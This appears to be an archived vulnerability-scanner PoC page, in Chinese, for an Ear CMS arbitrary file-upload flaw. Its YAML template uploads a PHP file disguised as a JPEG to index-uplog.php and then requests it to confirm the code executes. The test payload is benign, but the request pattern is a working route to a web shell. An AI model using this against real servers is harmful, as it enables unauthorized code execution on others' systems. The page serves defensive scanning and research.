---
title: 'earcms-index-uplog-php-file-upload: Ear CMS index file upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ear CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/earcms-index-uplog-php-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/-YWhJCeLMVxinTUzIbNW3hsXC0wzs2gIx0JwwfRnaqD-XQV7pMAmRh2q0iiNlCxH-hu_-F5gOgW0PZfFZow-awgrtxBVhbGC
references:
- https://github.com/emadshanab/goby-poc6/blob/master/EarCMS-index-uplog.php-File-Upload-GetShell.json
- https://cve.imfht.com/detail/CVE-2020-18912?lang=en
- https://nvd.nist.gov/vuln/detail/CVE-2020-18912
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/EarCMS-index-uplog.php-File-Upload-GetShell.json
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
---

# earcms-index-uplog-php-file-upload: Ear CMS index file upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-YWhJCeLMVxinTUzIbNW3hsXC0wzs2gIx0JwwfRnaqD-XQV7pMAmRh2q0iiNlCxH-hu_-F5gOgW0PZfFZow-awgrtxBVhbGC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ear CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="EearCMS"

## PoC

```yaml
id: earcms-index-uplog-php-file-upload

info:
  name: Ear CMS index file upload
  author: xpoc,sharecast
  severity: critical
  verified: true
  description: |
    fofa: app="EearCMS"
  reference:
    - https://zhuanlan.zhihu.com/p/81934322
  tags: earcms,upload
  created: 2023/06/23

set:
  r1: randomInt(40000, 44800)
  r2: randomInt(44801, 84800)
  r3: md5(string(r2))
  rboundary: randomLowercase(8)
  randname: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /source/pack/upload/index-uplog.php
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"time\"\r\n\n{{r3}}\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"app\"; filename=\"{{randname}}.php\"\r\nContent-Type: image/jpeg\r\n\r\n<?php echo md5({{r1}});unlink(__FILE__);?>\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: response.status == 200 && response.body.bcontains(b"php")
  r1:
    request:
      method: GET
      path: /data/tmp/{{r3}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(r1))))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_earcms-index-uplog-php-file-upload-ear-cms-index-file-upload.yaml`](../../pocs/2025/2025_earcms-index-uplog-php-file-upload-ear-cms-index-file-upload.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/earcms-index-uplog-php-file-upload.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/EarCMS-index-uplog.php-File-Upload-GetShell.json
- https://cve.imfht.com/detail/CVE-2020-18912?lang=en
- https://nvd.nist.gov/vuln/detail/CVE-2020-18912
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/EarCMS-index-uplog.php-File-Upload-GetShell.json
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
